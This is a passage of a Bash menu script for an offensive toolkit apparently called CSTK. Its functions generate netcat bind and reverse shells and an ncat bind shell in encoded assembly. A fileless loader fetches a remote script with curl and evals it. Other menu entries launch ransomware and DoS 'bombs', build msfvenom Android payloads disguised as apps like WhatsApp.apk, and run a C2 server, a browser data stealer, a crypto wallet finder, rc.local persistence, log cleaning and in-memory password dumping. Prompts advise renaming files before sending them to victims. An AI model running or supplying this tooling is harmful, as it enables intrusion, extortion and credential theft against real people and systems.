    payloads_nc_frame
    sleep 5
    echo -e "${P} \nDo you want to create a:${R} \n1${g} - binding netcat shell script${R} \n2${g} - reverse netcat shell script ${R} \n3${g} - binding netcat script in assembly language ${R} \n4 - Exit ${B} \nEnter option 1, 2, 3, or 4 to exit ${X} \n"
    read -r -n 1 -p "CSTK ==>  " opt
    until [[ "$opt" =~ ^[1-4]$ ]]; do
        echo -e "${R} \nBad option pick 1,2, 3 or 4 \n ${X}"
        read -r -n 1 -p "CSTK ==>  " opt
    done
    if [[ "$opt" -eq 1 ]]; then
        netcat_shells_bind
    elif [[ "$opt" -eq 2 ]]; then
        netcat_shells_reverse
    elif [[ "$opt" -eq 3 ]]; then
        netcat_shells_assembly
    else
        wait_and_return
    fi
}

# Class: PAYLOADS - Tool: Netcat Bind Shell Payload - Option 1-A
netcat_shells_bind() {
    engagement_dispatch_guard netcat_shells_bind || { wait_and_return; return 1; }
    local file ncb template final_script
    file="$lib/NetcatBindShell"
    ncb="$lib/HCDOUNASIXNTM7Q3YR-X-encoded.enc"
    trap 'rm -f "$lib/NetcatBindShell" "$lib/NetcatBindShell.x.c"' SIGQUIT SIGILL SIGTERM SIGHUP EXIT 2>/dev/null
    clear
    payloads_nc_frame
    getip
    dec_file "$ncb" "$file" || return 1
    template=$(cat "$file")
    final_script=$(echo "$template" | awk -v ip="$chosen_ip" -v port="$chosen_port" '{ gsub(/IP/, ip) ; gsub(/PORT/, port) ; print }')
    echo "$final_script" > "$file" # create full correct script
    shc -r -f "$file" -o "$Malware/NetcatBindingShellScript" # compile script
    rm -f "$file" "$file.x.c" 2>/dev/null  # remove junk files
    trap - SIGQUIT SIGILL SIGTERM SIGHUP EXIT
    echo -e "${g} File \"NetcatBindingShellScript\" is ready and executable in the $Malware folder. \n Change the name of file before sending to target. ${X}"
    if runtime_logging_enabled; then
        echo -e "User Name:\t$USER\nDate and Time\t$DATE\nUser Port:\t$chosen_port\nScript Ran:\tnetcat binding shell create" >>"$log/NetcatBindShell.log"
    fi
    show_tty_upgrade_hint
    wait_and_return
}

# Class: PAYLOADS - Tool: Netcat Reverse Shell - Option 1-B
netcat_shells_reverse() {
    engagement_dispatch_guard netcat_shells_reverse || { wait_and_return; return 1; }
    local file ncr template final_script
    file="$lib/NetcatReverseShell"
    ncr="$lib/QI2NTM7Q3YRVBGDBR-X-encoded.enc"
    trap 'rm -f "$lib/NetcatReverseShell" "$lib/NetcatReverseShell.x.c"' SIGQUIT SIGILL SIGTERM SIGHUP EXIT 2>/dev/null
    clear
    getip
    payloads_nc_frame
    dec_file "$ncr" "$file" || return 1
    template=$(cat "$file")
    final_script=$(echo "$template" | awk -v ip="$chosen_ip" -v port="$chosen_port" '{ gsub(/IP/, ip) ; gsub(/PORT/, port) ; print }')
    echo "$final_script" > "$file" # create full correct script
    shc -r -f "$file" -o "$Malware"/NetcatReverseShellScript # compile script
    rm -f "$file" "$file.x.c" 2>/dev/null                      # remove junk files
    trap - SIGQUIT SIGILL SIGTERM SIGHUP EXIT
    echo -e "${g} File \"NetcatReverseShellScript\" is ready and executable in the $Malware folder. \nChange the name of file before sending to target. ${X}"
    if runtime_logging_enabled; then
        echo -e "User Name:\t$USER\nDate and Time:\t$DATE\nUser IP and Port used:\t$chosen_ip:$chosen_port\nTool Used:\tNetcat Reverse shell create\n\n" >>"$log/NetcatReverseShell.log"
    fi
    show_tty_upgrade_hint
    wait_and_return
}

# Class: PAYLOADS - Tool: Netcat Assembly Shell - Option 1-C
netcat_shells_assembly() {
    engagement_dispatch_guard netcat_shells_assembly || { wait_and_return; return 1; }
    trap 'rm -f "$Malware/execute.asm" "$Malware/execute.o"; secure_user_data_permissions >/dev/null 2>&1 || true' SIGQUIT SIGILL SIGTERM SIGHUP EXIT 2>/dev/null
    clear
    payloads_nc_frame
    sleep 5
    if ! command -v nasm >/dev/null; then
        echo "Program nasm not installed"
        wait_and_return
    fi
    if ! command -v ld >/dev/null; then
        echo "Program ld not installed"
        wait_and_return
    fi
    echo "U0VDVElPTiAuZGF0YQpjb21tYW5kICAgICAgICAgZGIgICAgICAnL2Jpbi9uY2F0JywgMGgKYXJnMSAgICAgICAgICAgIGRiICAgICAgJy1scCA0NDQ0JywgMGgKYXJnMiAgICAgICAgICAgIGRiICAgICAgJy1lJywgMGgKYXJnMyAgICAgICAgICAgIGRiICAgICAgJy9iaW4vYmFzaCcsIDBoCmFyZ3VtZW50cyAgICAgICBkZCAgICAgIGNvbW1hbmQKICAgICAgICAgICAgICAgIGRkICAgICAgYXJnMQogICAgICAgICAgICAgICAgZGQgICAgICBhcmcyCiAgICAgICAgICAgICAgICBkZCAgICAgIGFyZzMKZW52aXJvbm1lbnQgICAgIGRkICAgICAgMGgKClNFQ1RJT04gLnRleHQKZ2xvYmFsICBfc3RhcnQKCl9zdGFydDoKCiAgICBtb3YgICAgIGVkeCwgZW52aXJvbm1lbnQKICAgIG1vdiAgICAgZWN4LCBhcmd1bWVudHMKICAgIG1vdiAgICAgZWJ4LCBjb21tYW5kCiAgICBtb3YgICAgIGVheCwgMTEKICAgIGludCAgICAgODBoCg==" | base64 -d >"$Malware/execute.asm"
    nasm -f elf "$Malware/execute.asm"
    ld -m elf_i386 "$Malware/execute.o" -o "$Malware/execute"
    rm -f "$Malware/execute.asm" "$Malware/execute.o"
    trap - SIGQUIT SIGILL SIGTERM SIGHUP EXIT
    echo -e "File named 'execute' is in the $Malware folder\nYou can change the name if you wish\nRunning the program Example: ./execute"
    wait_and_return
}

# Class: PAYLOADS - Tools: Linux Back door Creator - Option 2
rev_shells() {
    engagement_dispatch_guard rev_shells || { wait_and_return; return 1; }
    local rvs file template final_script
    rvs="$lib/YXOKETATIH4WMF4KG-X-encoded.enc"
    file="$lib/LinuxReverseShell"
    trap 'rm -f "$lib/LinuxReverseShell" "$lib/LinuxReverseShell.x.c"' SIGQUIT SIGILL SIGTERM SIGHUP EXIT 2>/dev/null
    clear
    payloads_linuxshells_frame
    sleep 5
    getip
    dec_file "$rvs" "$file" || return 1
    template=$(cat "$file")
    final_script=$(echo "$template" | awk -v ip="$chosen_ip" -v port="$chosen_port" '{ gsub(/IP/, ip) ; gsub(/PORT/, port) ; print }')
    echo "$final_script" > "$file"
    shc -r -f "$file" -o "$Malware"/RevShell
    rm -f "$file" "$file.x.c"
    trap - SIGQUIT SIGILL SIGTERM SIGHUP EXIT
    echo -e "${g} File \"RevShell\" is ready and executable in the $Malware folder. \n Change the name of file before sending to victim. ${X}"
    if runtime_logging_enabled; then
        echo -e "User Name:\t$USER\nDate and Time:\t$DATE\nIP and Port used:\t$chosen_ip:$chosen_port\nProgram Name:\tReverse shell generate" >>"$log/ReverseShells.log"
    fi
    show_tty_upgrade_hint
    wait_and_return
}

# Class: PAYLOADS - Tools: Ransomware - Option 3
ransomware_shell_options() {
    engagement_dispatch_guard ransomware_shell_options || { wait_and_return; return 1; }
    clear
    payloads_ransomware_frame
    sleep 5
    echo -e "${P} Choose option:${G} \n 1 - A Go program for Windows or Linux that encrypts the home directory and its subdirectories ${g} \n 2 - A script that encrypts the Linux file system under /root and /home/USER. ${X}"
    read -r -n 1 -p "${R} Enter number 1 or 2 CSTK ==>  " opt
    if [[ "$opt" = 1 ]]; then
        ransomware_in_go
    elif [[ "$opt" = 2 ]]; then
        ransomware_quick_dirty
    else
        echo -e "${R} Bad option ${X}"
        exit 2
    fi
}

# Class: PAYLOADS - Tools: Ransomware in Go - Option 3-A
ransomware_in_go() {
    engagement_dispatch_guard ransomware_in_go || { wait_and_return; return 1; }
    local file
    file="$bin/Payload_ransomware_golang"
    export CSTK_MAIN_RUNNER=1
    "$cstk_wrapper" "$file"
    wait_and_return
}
# Class: PAYLOADS - Tool: Ransomware encrypt/decrypt script - Option 3
ransomware_quick_dirty() {
    engagement_dispatch_guard ransomware_quick_dirty || { wait_and_return; return 1; }
    local file
    file="$home_dir/scripts/bin/Payload_ransomware"
    export CSTK_MAIN_RUNNER=1
    "$cstk_wrapper" "$file"
    wait_and_return
}

# Class:PAYLOADS - Tool:Multi reverse shell option script - Option 4 (wrapper used)
rev_shells_all() {
    engagement_dispatch_guard rev_shells_all || { wait_and_return; return 1; }
    local mss file DES_DIR start_files end_files new_files
    mss="$lib/KEpwd83JDNWO864ErrfdPl-X-encoded.enc"
    file="$bin/multi_shells_script.sh"
    trap 'rm -f "$bin/multi_shells_script.sh"' SIGQUIT SIGILL SIGTERM SIGHUP EXIT 2>/dev/null
    clear
    payloads_allshells_frame
    sleep 5
    start_files=$(ls "$PWD")
    DES_DIR="$Malware"
    export CSTK_MAIN_RUNNER=1
    dec_file "$mss" "$file" || return 1
    chmod +x "$file"
    "$cstk_wrapper" "$file"
    end_files=$(ls "$PWD")
    new_files=$(comm -13 <(echo "$start_files" | sort) <(echo "$end_files" | sort))
    for file in $new_files; do
        if [ -f "$file" ]; then
            mv "$file" "$DES_DIR"
        fi
    done
    rm -f "$bin/multi_shells_script.sh"
    trap - SIGQUIT SIGILL SIGTERM SIGHUP EXIT
    show_tty_upgrade_hint
    wait_and_return
}

# Class: PAYLOADS - Tool: no touch disk payload - Option 5
no_touch_script() {
    engagement_dispatch_guard no_touch_script || { wait_and_return; return 1; }
    local file HTTP HOST SCRIPT out_script template script
    file="$bin/NoTouchScript.sh"
    trap 'rm -f "$bin/NoTouchScript.sh" "$bin/NoTouchScript.sh.x.c"' SIGQUIT SIGILL SIGTERM SIGHUP EXIT 2>/dev/null
    clear
    payloads_notouch_frame
    sleep 5
    echo -e "${B} \nIs website http or https:?"
    read -r -p "CSTK ==>  " HTTP
    echo -e "${G} \nEnter the host address where the target will get the in memory script from Example: 192.168.1.1 or google.com \n ${X}"
    read -r -p "CSTK ==>  " HOST
    echo -e "${g} \nEnter the scripts path for target to grab and run in memory Example: payload-in-memory.sh \n ${X}"
    read -r -p "CSTK ==>  " SCRIPT
    echo -e "${B} \nEnter a final script name to output\n ${X}"
    read -r out_script
    echo 'IyEvYmluL2Jhc2gKClg9JChjdXJsIC1mc1NMICJfaHR0cDovL19ob3N0L19zY3JpcHQiKQpldmFsICIkWCIgMj4vZGV2L251bGwgJiBjbGVhcgpybSAtcmYgLS0gIiQwIgo=' | base64 -d > "$file"
    template=$(cat "$file")
    script=$(echo "$template" | awk -v HTTP="$HTTP" -v HOST="$HOST" -v SCRIPT="$SCRIPT" '{ gsub(/_http/, HTTP) ; gsub(/_host/, HOST) ; gsub(/_script/, SCRIPT) ; print }')
    echo "$script" > "$file"
    shc -r -f "$file" -o "$Malware/$out_script"
    rm -f "$file.x.c" "$file"
    trap - SIGQUIT SIGILL SIGTERM SIGHUP EXIT
    echo -e "\n\n ${P} File $out_script is available in the Malware folder ${X} \n"
    if runtime_logging_enabled; then
        echo -e "User:\t$USER\nDate:\t$DATE\nProgram used:\tin memory payload\nTarget URL and script:\t$HTTP://$HOST/$SCRIPT\n" >> "$log/no-touch-payload.log"
    fi
    wait_and_return
}

# Class: PAYLOADS - Tool: DoS Bomb Attack - Option 6 (Wrapper used)
dos_bomb_attack() {
    engagement_dispatch_guard dos_bomb_attack || { wait_and_return; return 1; }
    local file
	file="$bin/Payload_bomb_attacks"
    payloads_dosbomb_frame
    sleep 5
    echo -e "${R} \nThese attacks have 3 available methods, Bombs are placed in the Malware folder and instructions are printed to the screen. ${G} \nContinue? \(Y\)es \(N\)o \n ${X}"
    read -r -p "CSTK ==>  " bomb

    if [[ "$bomb" =~ ^[Nn]$ ]]; then
        wait_and_return
    elif [[ "$bomb" =~ ^[Yy]$ ]]; then
        export CSTK_MAIN_RUNNER=1
        "$cstk_wrapper" "$file"
    else
        dos_bomb_attack
    fi

    wait_and_return
}

# Class: PAYLOADS - Tool: SSH Attack - Option 7 (Wrapper used)
ssh_attack() {
    engagement_dispatch_guard ssh_attack || { wait_and_return; return 1; }
    local file
	file="$bin/Payload_make_ssh_keys"
    payloads_sshattack_frame
    sleep 5
    export CSTK_MAIN_RUNNER=1
    "$cstk_wrapper" "$file"
    wait_and_return
}

# Class: PAYLOADS - Tool: Metasploit payload tools - Option 8 (Wrapper used)
msf_payloads() {
    engagement_dispatch_guard msf_payloads || { wait_and_return; return 1; }
    local msfvenom_bin msf_embed_binary
	msfvenom_bin="$bin/msf_payload_create"
	msf_embed_binary="$bin/msf_payload_inject"
    payloads_msf_frame
    sleep 5
    export CSTK_MAIN_RUNNER=1
    echo -e "Do you want to \n 1) Create a new authorized-test payload using msfvenom \n 2) Inject a payload into a compatible Windows PE executable "
    read -r num
    case "$num" in
        1) "$cstk_wrapper" "$msfvenom_bin" ;;
        2) "$cstk_wrapper" "$msf_embed_binary" ;;
        *) exit ;;
    esac
    wait_and_return
}

# Class: PAYLOADS - Tool: APK Builder (msfvenom) - Option 9 (Wrapper used)
apk_killer() {
    engagement_dispatch_guard apk_killer || { wait_and_return; return 1; }
	local file
	file="$bin/Payload_apk_builder"
    clear
    payloads_apk_frame
    sleep 5
    export CSTK_MAIN_RUNNER=1
    echo -e "\n  Choose connection type: \n1\) Meterpreter \n2\) Shell \n"
    read -r -n 1 -p "CSTK ==>  " con
    if [[ "$con" = 1 ]]; then
        type="meterpreter"
        elif [[ "$con" = 2 ]]; then
        type="shell"
    else
        echo "Bad Option"
        exit 2
    fi
    clear
    echo -e "\nChoose connection method:\n1\) tcp\n2\) http\n3\) https\n"
    read -r -n 1 -p "CSTK ==>  " met
    if [[ "$met" = 1 ]]; then
        payload="android/$type/reverse_tcp"
    elif [[ "$met" = 2 ]]; then
        payload="android/$type/reverse_http"
    elif [[ "$met" = 3 ]]; then
        payload="android/$type/reverse_https"
    else
        echo "Bad Option"
        error_font
    fi
    clear
    echo -e "\nEnter IP Address for malware script to connect back to:\n"
    read -r -p "CSTK ==>  " ipa
    clear
    echo -e "\nEnter port number to use: \(1-65535\)\n"
    read -r -p "CSTK ==>  " ipp
    clear
    echo -e "\nEnter finished apk app name to use\nExample: WhatsApp.apk\n"
    read -r -p "CSTK ==>  " fileO
    export CSTK_MAIN_RUNNER=1
    "$cstk_wrapper" "$file" -p "$payload" LHOST="$ipa" LPORT="$ipp" -o "$fileO"
    wait_and_return
}
# Class: PAYLOADS - Tool: Command And Control Server - Option A (Wrapper used)
cnc_server() {
    engagement_dispatch_guard cnc_server || { wait_and_return; return 1; }
    file="$bin/Payload_CommandAndControl"
    clear
    payloads_cnc_server_frame
    sleep 5
    export CSTK_MAIN_RUNNER=1
    "$cstk_wrapper" "$file"
    wait_and_return
}
# ##### POST EXPLOIT TOOLS #####
# Class: POST EXPLOIT - Tools: Check if VM - Option 1
check_the_vm() {
    engagement_dispatch_guard check_the_vm || { wait_and_return; return 1; }
	local file
	file="$bin/PostEx_am_i_on_a_vm"
    clear
    postx_vm_frame
    sleep 5
    export CSTK_MAIN_RUNNER=1
    "$cstk_wrapper" "$file"
    wait_and_return
}

# Class: POST EXPLOIT - Tool: Web Browser Info Stealer - Option 2 (Wrapper used)
browser_data_wrapper() {
    engagement_dispatch_guard browser_data_wrapper || { wait_and_return; return 1; }
	local file
	file="$bin/PostEx_browser_thief"
    clear
    postx_browserthief_frame
    sleep 5
    export CSTK_MAIN_RUNNER=1
    "$cstk_wrapper" "$file" --all
    wait_and_return
}

# Class: POST EXPLOIT - Tool: Crypto Finder - Option 3 (Wrapper Used)
crypto_catch() {
    engagement_dispatch_guard crypto_catch || { wait_and_return; return 1; }
    local file
    file="$bin/Crypto_Catch"
    clear
    postx_crypto_frame
    sleep 5
    export CSTK_MAIN_RUNNER=1
    "$cstk_wrapper" "$file"
    wait_and_return
}

# Class: POST EXPLOIT - Tool: File Permissions Exploit - Option 4 (Wrapper Used)
check_gtfob() {
    engagement_dispatch_guard check_gtfob || { wait_and_return; return 1; }
	local file
	file="$bin/PostEx_GTFONow"
    clear
    postx_file_frame
    sleep 5
    echo "Do you know the sudo password? Y/n"
    read -r pass
    export CSTK_MAIN_RUNNER=1
    if [[ -z "$pass" || "$pass" =~ ^[Yy]$ ]]; then
        "$cstk_wrapper" "$file" --level 2 --sudo_password -a
    else
        "$cstk_wrapper" "$file" --level 2 -a
    fi
    wait_and_return
}

# Class: POST EXPLOIT - Tool: Kernel Exploit - Option 5 (Wrapper Used)
linux_exploits_check() {
    engagement_dispatch_guard linux_exploits_check || { wait_and_return; return 1; }
    local file
    file="$bin/PostEx_linux_exploit_checker"
    clear
    postx_kernal_frame
    sleep 5
    export CSTK_MAIN_RUNNER=1
    "$cstk_wrapper" "$file"
    wait_and_return

}

# Class: POST EXPLOIT - Tool: Command on start up - Option 6
startup_command() {
    engagement_dispatch_guard startup_command || { wait_and_return; return 1; }
    clear
    postx_onstart_frame
    sleep 5
    local LOOT_FILE="$Loot/embed_command_on_start.txt"
    exec > >(tee -a "$LOOT_FILE") 2>&1
    echo -e "${G} \nEnter command to run at startup ${X}"
    read -r -p "CSTK ==>  " command
    local encoded decoder
    encoded=$(printf '%s' "$command" | base64 | tr -d '\n')
    decoder="printf '%s' '$encoded' | base64 -d | bash"
    echo "$decoder" >>/etc/rc.local
    echo -e "${P} \nAppended encoded command to ${R} /etc/rc.local ${X}"
    wait_and_return
}

# Class: POST EXPLOIT - Tool: Brute force archive - Option 7 (Wrapper Used)
brute_force_file() {
    engagement_dispatch_guard brute_force_file || { wait_and_return; return 1; }
	local file
	file="$bin/PostEx_bruteforce_archive"
    clear
    postx_bruteforce_frame
    sleep 5
    export CSTK_MAIN_RUNNER=1
    "$cstk_wrapper" "$file"
    wait_and_return
}

# Class: POST EXPLOIT - Tool: Files of interest - Option 8 (Wrapper Used)
files_of_interest() {
    engagement_dispatch_guard files_of_interest || { wait_and_return; return 1; }
	local file
	file="$bin/PostEx_filesofinterest"
    clear
    postx_foi_frame
    sleep 5
    export CSTK_MAIN_RUNNER=1
    "$cstk_wrapper" "$file"
    wait_and_return
}

# Class: POST EXPLOIT - Tool: Rootkits Option 9 (WRAPPER USED)
# REMOVED

# Class: POST EXPLOIT - Tool: In-Memory Password Audit - Option 10
inmem_password_stealer() {
    engagement_dispatch_guard inmem_password_stealer || { wait_and_return; return 1; }
    local dir file runner answer save_output output_file rc process supported_found
    dir="$home_dir/Other/Downloads/mimipenguin/"
    file="$dir/mimipenguin"
    clear
    postx_inmem_frame
    echo -e "${Y}This legacy, best-effort audit reads live process memory as root.${X}"
    echo "It supports only selected GDM, GNOME Keyring, LightDM, SSHD, VSFTPD, and Apache processes."
    echo "No output can simply mean that no supported process retained a recoverable plaintext password."
    echo

    if [[ -x /usr/local/bin/mimipenguin.py ]]; then
        runner=(python3 /usr/local/bin/mimipenguin.py)
    elif [[ -x /usr/local/bin/mimipenguin.sh ]]; then
        runner=(bash /usr/local/bin/mimipenguin.sh)
    elif [[ -f "$file.py" ]]; then
        runner=(python3 "$file.py")
    elif [[ -f "$file.sh" ]]; then
        runner=(bash "$file.sh")
    else
        echo -e "${R}[ ERROR ] MimiPenguin is not installed and no source copy was found.${X}"
        echo "Run the CSTK installer to repair the installation."
        return 3
    fi

    supported_found="no"
    for process in gdm-password gnome-keyring-daemon lightdm sshd vsftpd apache2; do
        if pgrep -f -- "$process" >/dev/null 2>&1; then
            echo -e "${G}[ FOUND ] Supported live process: $process${X}"
            supported_found="yes"
        fi
    done
    if [[ "$supported_found" != "yes" ]]; then
        echo -e "${Y}[ INFO ] No supported live process was detected; no password recovery is expected.${X}"
        wait_and_return
        return 0
    fi

    read -r -p "Run the intrusive live-memory audit now? [y/N]: " answer
    [[ "$answer" =~ ^[Yy]$ ]] || { wait_and_return; return 0; }

    save_output="no"
    read -r -p "Save unredacted output in your private Loot directory? [y/N]: " answer
    if [[ "$answer" =~ ^[Yy]$ ]]; then
        save_output="yes"
        output_file="$Loot/in-memory-password-audit-$(date +%Y%m%d-%H%M%S).txt"
        run_as_cstk_user touch -- "$output_file" || return 1
        run_as_cstk_user chmod 600 -- "$output_file" || return 1
        echo -e "${Y}[ WARNING ] The saved file may contain plaintext credentials.${X}"
        sudo "${runner[@]}" 2>&1 | tee -- "$output_file"
        rc=${PIPESTATUS[0]}
        chown -- "$user:$user_group" "$output_file" || return 1
        chmod 600 -- "$output_file" || return 1
        echo "Result saved to $output_file"
    else
        sudo "${runner[@]}"
        rc=$?
    fi

    if [[ "$rc" -ne 0 ]]; then
        echo -e "${R}[ ERROR ] The memory audit exited with status $rc.${X}"
    else
        echo -e "${Y}[ INFO ] If no credential line appeared, no supported recoverable password was found.${X}"
    fi
    if [[ "$save_output" == "yes" && ! -s "$output_file" ]]; then
        echo -e "${Y}[ INFO ] The saved result is empty.${X}"
    fi
    wait_and_return
    return "$rc"
}

# ##### ETC #####
# Class: ETC - Tool: Users and Shells - Option 1 (AWK)
users_and_shells() {
    engagement_dispatch_guard users_and_shells || { wait_and_return; return 1; }
    clear
    etc_usershells_frame
    sleep 5
    local LOOT_FILE
    LOOT_FILE="$Loot/users_and_shells.txt"
    /usr/bin/awk -F: '
    BEGIN {
        printf("\n\n%s\n", "/etc/passwd accounts with login shells");
        printf("%s\n", "------------------------------------------");
    }
    {
        if ($7 ~ /sh/) { printf("%10s uses the shell %s\n", $1, $7); }
    }
    ' /etc/passwd | tee -a "$LOOT_FILE"
    echo "Users and shells saved in $LOOT_FILE"
    wait_and_return
}

# Class: ETC - Tool: Python Web server - Option 2 (Wrapper Used)
py_web_server() {
    engagement_dispatch_guard py_web_server || { wait_and_return; return 1; }
	local file
	file="$bin/Etc_py_web_server"
    clear
    etc_webserver_frame
    sleep 5
    export CSTK_MAIN_RUNNER=1
    "$cstk_wrapper" "$file"
    wait_and_return
}

# Class: ETC - Tool: File Extractor - Option 3 (Wrapper Used)
extract_arch() {
    engagement_dispatch_guard extract_arch || { wait_and_return; return 1; }
	local file
	file="$bin/Etc_extract_archive"
    clear
    etc_extract_frame
    sleep 5
    export CSTK_MAIN_RUNNER=1
    "$cstk_wrapper" "$file"
    wait_and_return
}

# Class: ETC - Tool: openssl helper - Option 4 (Wrapper Used)
r_b_g_wrapper() {
    engagement_dispatch_guard r_b_g_wrapper || { wait_and_return; return 1; }
	local file
	file="$bin/Etc_openssl_helper"
    clear
    etc_openssl_frame
    sleep 5
    export CSTK_MAIN_RUNNER=1
    "$cstk_wrapper" "$file"
    wait_and_return
}

# Class: ETC - Tool: Gpg Look a like - Option 5 (Wrapper Used)
gpg_lookalike_wrapper() {
    engagement_dispatch_guard gpg_lookalike_wrapper || { wait_and_return; return 1; }
	local file
	file="$bin/Etc_gpg_enc_dec"
    clear
    etc_secret_frame
    sleep 5
    export CSTK_MAIN_RUNNER=1
    "$cstk_wrapper" "$file"
    wait_and_return
}

# Class: ETC - Tool: Create exe Binary - Option 6 (Wrapper Used)
create_exe_binary() {
    engagement_dispatch_guard create_exe_binary || { wait_and_return; return 1; }
	local file
	file="$bin/Etc_make_binary"
    clear
    etc_binary_frame
    sleep 5
    export CSTK_MAIN_RUNNER=1
    "$cstk_wrapper" "$file"
    wait_and_return
}

# Class: ETC - Tool: Post exploit tools to go - Option 7
post_x_2_go() {
    engagement_dispatch_guard post_x_2_go || { wait_and_return; return 1; }
	local file
	file="$lib/CSTK_Zip2Go.zip"
    [[ -t 1 ]] && clear
    etc_postx_frame
    if [[ ! -f "$file" ]]; then
        echo -e "${R}Missing required archive: $file${X}"
        wait_and_return
        return
    fi
    if ! cp -- "$file" "$Malware/"; then
        echo -e "${R}Unable to copy CSTK_Zip2Go.zip to $Malware.${X}"
        wait_and_return
        return
    fi
    echo "CSTK_Zip2Go.zip (portable assessment edition) is located in the $Malware folder"
    echo "Extract the complete CSTK_2Go directory and read its README before running run_me.sh."
    wait_and_return
}

# Class: ETC - Tool: Array Encrypted Script - Option 8 (Wrapper Used)
array_enc_script() {
    engagement_dispatch_guard array_enc_script || { wait_and_return; return 1; }
	local file
	file="$bin/Etc_array_enc"
    clear
    etc_array_frame
    sleep 5
    export CSTK_MAIN_RUNNER=1
    "$cstk_wrapper" "$file"
    wait_and_return
}

# Class: ETC - Tool: Log Cleaner - Option 9 (Wrapper Used)
log_cleaning_tool() {
    engagement_dispatch_guard log_cleaning_tool || { wait_and_return; return 1; }
	local file
	file="$bin/Etc_log_cleaner"
    clear
    etc_logclean_frame
    sleep 5
    export CSTK_MAIN_RUNNER=1
    "$cstk_wrapper" "$file"
    wait_and_return
}
# Class: ETC - Tool: Arsenal - Option A
arsenal() {
    engagement_dispatch_guard arsenal || { wait_and_return; return 1; }
    local file
    file="$(command -v arsenal-ng || true)"
    if [[ -z "$file" || ! -x "$file" ]]; then
        echo -e "${R}arsenal-ng is not installed or is not executable.${X}" >&2
        echo -e "${Y}Install the arsenal-ng package, then try again.${X}" >&2
        wait_and_return
        return 1
    fi
    clear
    etc_arsenal_frame
    sleep 5
    export CSTK_MAIN_RUNNER=1
    "$cstk_wrapper" "$file"
    wait_and_return
}

# Class: ETC - Tool: Hash Identify - Option B (Wrapper Used)
hash_id() {
    engagement_dispatch_guard hash_id || { wait_and_return; return 1; }
    local file
    file="$bin/Etc_hash_idenify"
    clear
    etc_hashid_frame
    sleep 5
    export CSTK_MAIN_RUNNER=1
    "$cstk_wrapper" "$file"
    wait_and_return
}

# Class: ETC - Tool: CSTK AI Analyst - Option C
cstk_ai_analyst() {
    engagement_dispatch_guard cstk_ai_analyst || { wait_and_return; return 1; }
    local file
    file="$bin/Etc_cstk_ai"
    if [[ ! -f "$file" || ! -x "$file" || -L "$file" ]]; then
        echo -e "${R}CSTK AI Analyst is missing or is not a safe executable.${X}" >&2
        wait_and_return
        return 1
    fi
    clear
    etc_ai_frame
    # The analyst needs no privileged operation. Run it directly as the
    # invoking user so model traffic and private session state never run as root.
    stop_engagement_hud
    tput csr 0 "$(( $(tput lines 2>/dev/null || echo 24) - 1 ))" 2>/dev/null || true
    run_as_cstk_user env HOME="$user_home" USER="$user" LOGNAME="$user" "$file"
    start_engagement_hud
    wait_and_return
}

run_control_client() {
    if [[ "$#" == 1 && "$1" == engagements ]]; then
        run_engagement_helper list --format table
    else
        echo "Use the integrated engagement manager (G) for guarded operations." >&2
        return 1
    fi
}

# ##### DEFENSE: run read-only tools as the invoking user #####
web_tls_assessment() {
    engagement_dispatch_guard web_tls_assessment || return 1
    defense_web_tls_frame
    run_as_cstk_user "$bin/web_tls_security_assessment" "$@"
}

linux_security_assessment() {
    defense_linux_audit_frame
    if [[ -x "$bin/linux_security_audit" ]]; then
        engagement_dispatch_guard linux_security_assessment || return 1
        run_as_cstk_user "$bin/linux_security_audit" "$@"
    elif command -v lynis >/dev/null 2>&1; then
        # Only the fixed local audit runs without a session. Preserve scoped restrictions.
        if [[ -n "${CSTK_ENGAGEMENT_ID:-}" ]]; then
            engagement_dispatch_guard linux_security_assessment || return 1
        fi
        local stamp
        stamp="$(date +%Y%m%d-%H%M%S)-$$"
        echo 'Using Lynis. Runs as the invoking user; privileged checks may be incomplete.'
        run_as_cstk_user lynis audit system --quick --no-colors \
            --logfile "$CSTK_LOG_DIR/lynis-$stamp.log" \
            --report-file "$Loot/lynis-$stamp.dat"
    else
        echo '[SKIP] Install lynis or supply scripts/bin/linux_security_audit.'
        return 3
    fi
}

# Web Check accepts arbitrary targets in its own UI; retain the existing lab gate.
web_check_menu() {
    local action
    defense_web_check_frame
    printf '%b\n' "${C}WEB CHECK${X}" \
        "${Y}1${X} - ${G}Start / open browser${X}" \
        "${Y}2${X} - ${G}Stop${X}" \
        "${Y}3${X} - ${G}Status${X}"
    read -r -p "${C}Web Check ${Y}==> ${X}" action || return 0
    case "$action" in
        1) engagement_dispatch_guard web_check || return 1
           "$bin/cstk_containers" web-check start ;;
        2) "$bin/cstk_containers" web-check stop ;;
        3) "$bin/cstk_containers" web-check status ;;
        *) printf '%b\n' "${Y}Choose 1, 2, or 3.${X}"; return 2 ;;
    esac
}

project_security_assessment() {
    # Local file audit: no remote engagement target is probed.
    defense_project_frame
    "$bin/cstk_containers" project "$@"
}

defense_menu() {
    local choice target
    while true; do
        printf '%b\n' "${C}DEFENSE${X}" \
            "${Y}1${X} - ${G}Linux Security Audit${X}" \
            "${Y}2${X} - ${G}Web/TLS Security Assessment${X}" \
            "${Y}3${X} - ${G}Web Check ${B}(local browser)${X}" \
            "${Y}4${X} - ${G}Project Audit ${B}(dependencies / secrets / IaC)${X}" \
            "${Y}X${X} - ${R}Return${X}"
        read -r -p "${C}Defense ${Y}==> ${X}" choice || return 0
        case "$choice" in
            1) linux_security_assessment ;;
            2) read -r -p "${C}Explicit HTTP/HTTPS target URL: ${X}" target || return 0
               [[ -n "$target" ]] && web_tls_assessment "$target" ;;
            3) web_check_menu ;;
            4) read -r -p "${C}Local project directory: ${X}" target || return 0
               [[ -n "$target" ]] && project_security_assessment "$target" ;;
            [Xx]) return 0 ;;
            *) printf '%b\n' "${Y}Choose 1, 2, 3, 4, or X.${X}" ;;
        esac
    done
}

######################### MAIN SCRIPT #######################
if [[ $# -eq 1 ]]; then
    case "$1" in
    -h | -H)
        grep '^#//S' <"${BASH_SOURCE[0]}" | cut -c 5-
        exit
        ;;
    --help)
        grep '^#/' <"${BASH_SOURCE[0]}" | cut -c 5-
        exit
        ;;
    -v | -V)
        grep '^#//V' <"${BASH_SOURCE[0]}" | cut -c 5-
        exit
        ;;
    --version)
        grep '^#//W' <"${BASH_SOURCE[0]}" | cut -c 5-
        exit
        ;;
    esac
fi

if [[ $# -eq 1 && "$1" == "--refresh-hashes" ]]; then
    refresh_integrity_after_update
    exit $?
fi

if [[ $# -eq 1 && "$1" == "--doctor" ]]; then
    run_doctor
    exit $?
fi

handle_pending_automatic_update || exit 1
check_hash || exit 1
prepare_user_data_dirs || exit 1
trap finish_cstk_session EXIT

if [[ $# -eq 1 && "$1" == "--tour" ]]; then
    show_guided_tour
    tour_rc=$?
